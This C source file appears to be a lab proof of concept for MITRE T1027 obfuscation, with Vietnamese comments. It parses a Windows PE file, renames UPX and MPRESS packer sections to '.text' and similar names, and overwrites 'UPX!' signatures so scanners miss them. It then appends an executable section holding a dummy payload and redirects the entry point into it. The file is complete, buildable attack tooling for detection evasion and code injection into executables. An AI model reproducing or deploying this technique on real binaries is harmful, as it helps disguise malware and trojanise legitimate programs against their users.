/*
 * pe_manipulate.c - PE Section Manipulation
 * S09 PoC - T1027
 *
 * Build:
 *   cl src\pe_manipulate.c /Fe:bin\pe_manipulate.exe /nologo /Od /link kernel32.lib
 */

#pragma comment(lib, "kernel32.lib")

#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>

static double calc_entropy(const uint8_t *data, size_t len) {
    if (!len) return 0.0;
    size_t freq[256] = {0};
    for (size_t i = 0; i < len; i++) freq[data[i]]++;
    double e = 0.0;
    for (int i = 0; i < 256; i++) {
        if (!freq[i]) continue;
        double p = (double)freq[i] / (double)len;
        double x = p; int ex = 0;
        while (x < 0.5)  { x *= 2.0; ex--; }
        while (x >= 1.0) { x /= 2.0; ex++; }
        double t = x - 0.7213;
        e -= p * ((double)ex + (-0.5573 + t*(2.2035 + t*(-1.8711))));
    }
    return e;
}

static uint32_t align_up(uint32_t v, uint32_t a) {
    return a ? (v + a - 1) & ~(a - 1) : v;
}

static uint8_t *read_file(const char *path, size_t *sz) {
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open: %s\n", path); return NULL;
    }
    *sz = (size_t)GetFileSize(h, NULL);
    uint8_t *buf = (uint8_t*)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, *sz + 65536);
    DWORD rd = 0;
    ReadFile(h, buf, (DWORD)*sz, &rd, NULL);
    CloseHandle(h);
    return buf;
}

static int write_file(const char *path,
                      const uint8_t *data, size_t sz) {
    HANDLE h = CreateFileA(path, GENERIC_WRITE, 0,
                           NULL, CREATE_ALWAYS, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot write: %s\n", path); return 0;
    }
    DWORD wr = 0;
    WriteFile(h, data, (DWORD)sz, &wr, NULL);
    CloseHandle(h);
    return 1;
}

/* ════════════════════════════════════════════
   1. DUMP SECTIONS
   ════════════════════════════════════════════ */
static void dump_sections(const uint8_t *buf,
                          size_t file_size,
                          const char *label) {
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)buf;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return;
    IMAGE_NT_HEADERS *nt =
        (IMAGE_NT_HEADERS*)(buf + dos->e_lfanew);

    printf("\n[PE Info - %s]\n", label);
    printf("  Machine        : %s\n",
           nt->FileHeader.Machine == 0x8664 ? "x64":"x86");
    printf("  Sections       : %d\n",
           nt->FileHeader.NumberOfSections);
    printf("  EntryPoint RVA : 0x%08X\n",
           nt->OptionalHeader.AddressOfEntryPoint);
    printf("  ImageBase      : 0x%llX\n",
           (unsigned long long)nt->OptionalHeader.ImageBase);

    printf("\n  %-10s  %-10s  %-10s  %-10s  %-7s  %s\n",
           "Name","VirtAddr","VirtSize","RawSize","Entropy","Flags");
    printf("  %s\n",
           "----------------------------------------------------------");

    IMAGE_SECTION_HEADER *secs = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        char name[9] = {0};
        memcpy(name, secs[i].Name, 8);

        size_t off = secs[i].PointerToRawData;
        size_t rsz = secs[i].SizeOfRawData;
        if (off + rsz > file_size)
            rsz = (off < file_size) ? file_size - off : 0;

        double ent = calc_entropy(buf + off, rsz);

        DWORD ch = secs[i].Characteristics;
        char flags[8] = "-------";
        if (ch & IMAGE_SCN_MEM_READ)    flags[0] = 'R';
        if (ch & IMAGE_SCN_MEM_WRITE)   flags[1] = 'W';
        if (ch & IMAGE_SCN_MEM_EXECUTE) flags[2] = 'X';

        printf("  %-10s  0x%08X  0x%08X  0x%08X  %5.3f  %s%s\n",
               name,
               (unsigned)secs[i].VirtualAddress,
               (unsigned)secs[i].Misc.VirtualSize,
               (unsigned)secs[i].SizeOfRawData,
               ent, flags,
               ent > 7.0 ? "  <-- HIGH ENTROPY" : "");
    }
}

/* ════════════════════════════════════════════
   2. RENAME SECTIONS
   ════════════════════════════════════════════ */
static void rename_packer_sections(uint8_t *buf,
                                   size_t file_size) {
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)buf;
    IMAGE_NT_HEADERS *nt  =
        (IMAGE_NT_HEADERS*)(buf + dos->e_lfanew);
    IMAGE_SECTION_HEADER *secs = IMAGE_FIRST_SECTION(nt);

    struct { const char *old; const char *nw; } map[] = {
        { "UPX0",    ".text"  },
        { "UPX1",    ".rdata" },
        { "UPX2",    ".data"  },
        { "MPRESS1", ".text"  },
        { "MPRESS2", ".rdata" },
        { NULL, NULL }
    };

    int renamed = 0;
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        char name[9] = {0};
        memcpy(name, secs[i].Name, 8);
        for (int j = 0; map[j].old; j++) {
            if (_stricmp(name, map[j].old) == 0) {
                printf("  [Rename] %-8s -> %s\n",
                       name, map[j].nw);
                memset(secs[i].Name, 0, 8);
                strncpy((char*)secs[i].Name, map[j].nw, 8);
                renamed++;
            }
        }
    }

    /* Xoa "UPX!" magic bytes trong file */
    DWORD hdr_end = nt->OptionalHeader.SizeOfHeaders;
    int cleared = 0;
    for (size_t k = hdr_end; k + 4 <= file_size; k++) {
        if (memcmp(buf + k, "UPX!", 4) == 0) {
            memcpy(buf + k, "PKR!", 4);
            cleared++;
        }
    }

    if (renamed == 0 && cleared == 0)
        printf("  [OK] Khong co packer section names\n");
    if (cleared > 0)
        printf("  [Patch] Xoa %d 'UPX!' magic bytes\n", cleared);
}

/* ════════════════════════════════════════════
   3. THEM SECTION MOI
   ════════════════════════════════════════════ */
static int add_section(uint8_t *buf, size_t *file_size,
                       const char *name,
                       const uint8_t *data, size_t data_len,
                       DWORD characteristics) {
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)buf;
    IMAGE_NT_HEADERS *nt  =
        (IMAGE_NT_HEADERS*)(buf + dos->e_lfanew);
    WORD n = nt->FileHeader.NumberOfSections;
    if (n >= 96) return -1;

    IMAGE_SECTION_HEADER *secs = IMAGE_FIRST_SECTION(nt);
    IMAGE_SECTION_HEADER *last = &secs[n-1];

    uint32_t fa = nt->OptionalHeader.FileAlignment;
    uint32_t sa = nt->OptionalHeader.SectionAlignment;

    uint32_t new_raw = align_up(
        last->PointerToRawData + last->SizeOfRawData, fa);
    uint32_t new_rva = align_up(
        last->VirtualAddress + last->Misc.VirtualSize, sa);
    uint32_t new_rsz = align_up((uint32_t)data_len, fa);

    IMAGE_SECTION_HEADER *ns = &secs[n];
    memset(ns, 0, sizeof(*ns));
    strncpy((char*)ns->Name, name, 8);
    ns->Misc.VirtualSize  = (uint32_t)data_len;
    ns->VirtualAddress    = new_rva;
    ns->SizeOfRawData     = new_rsz;
    ns->PointerToRawData  = new_raw;
    ns->Characteristics   = characteristics;

    nt->FileHeader.NumberOfSections++;
    nt->OptionalHeader.SizeOfImage =
        align_up(new_rva + new_rsz, sa);

    memset(buf + new_raw, 0, new_rsz);
    if (data && data_len)
        memcpy(buf + new_raw, data, data_len);
    *file_size = new_raw + new_rsz;

    printf("  [AddSection] %-8s  RVA=0x%08X  "
           "Raw=0x%08X  Size=%u\n",
           name, new_rva, new_raw, new_rsz);
    return 0;
}

/* ════════════════════════════════════════════
   4. PATCH ENTRYPOINT
   ════════════════════════════════════════════ */
static void patch_ep(uint8_t *buf, uint32_t new_ep) {
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)buf;
    IMAGE_NT_HEADERS *nt  =
        (IMAGE_NT_HEADERS*)(buf + dos->e_lfanew);
    uint32_t old = nt->OptionalHeader.AddressOfEntryPoint;
    nt->OptionalHeader.AddressOfEntryPoint = new_ep;
    printf("  [PatchEP]  0x%08X -> 0x%08X\n", old, new_ep);
}

/* ════════════════════════════════════════════
   MAIN
   ════════════════════════════════════════════ */
int main(int argc, char *argv[]) {
    if (argc < 3) {
        printf("S09 PE Manipulator - T1027\n\n");
        printf("Usage  : pe_manipulate.exe <input.exe> <output.exe>\n");
        printf("Example: pe_manipulate.exe "
               "C:\\Windows\\notepad.exe bin\\out.exe\n");
        return 1;
    }

    size_t file_size = 0;
    uint8_t *buf = read_file(argv[1], &file_size);
    if (!buf) return 1;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)buf;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        printf("[-] Not a PE file!\n");
        HeapFree(GetProcessHeap(), 0, buf);
        return 1;
    }

    printf("================================================\n");
    printf("  S09 PE Manipulator - T1027\n");
    printf("================================================\n");

    /* 1. Dump truoc */
    dump_sections(buf, file_size, "BEFORE");

    /* 2. Rename */
    printf("\n[*] Renaming packer sections...\n");
    rename_packer_sections(buf, file_size);

    /* 3. Them section .s09 */
    printf("\n[*] Adding new section '.s09'...\n");
    uint8_t payload[64];
    for (int i = 0; i < 64; i++)
        payload[i] = (uint8_t)(i ^ 0xCC);
    add_section(buf, &file_size, ".s09",
                payload, sizeof(payload),
                IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_EXECUTE
                | IMAGE_SCN_CNT_CODE);

    /* 4. Patch EP */
    printf("\n[*] Patching EntryPoint...\n");
    IMAGE_NT_HEADERS *nt =
        (IMAGE_NT_HEADERS*)(buf + dos->e_lfanew);
    WORD n = nt->FileHeader.NumberOfSections;
    IMAGE_SECTION_HEADER *last_sec =
        IMAGE_FIRST_SECTION(nt) + (n - 1);
    patch_ep(buf, last_sec->VirtualAddress);

    /* 5. Dump sau */
    dump_sections(buf, file_size, "AFTER");

    /* 6. Ghi output */
    write_file(argv[2], buf, file_size);
    printf("\n[+] Output: %s (%zu bytes)\n",
           argv[2], file_size);
    printf("================================================\n");

    HeapFree(GetProcessHeap(), 0, buf);
    return 0;
}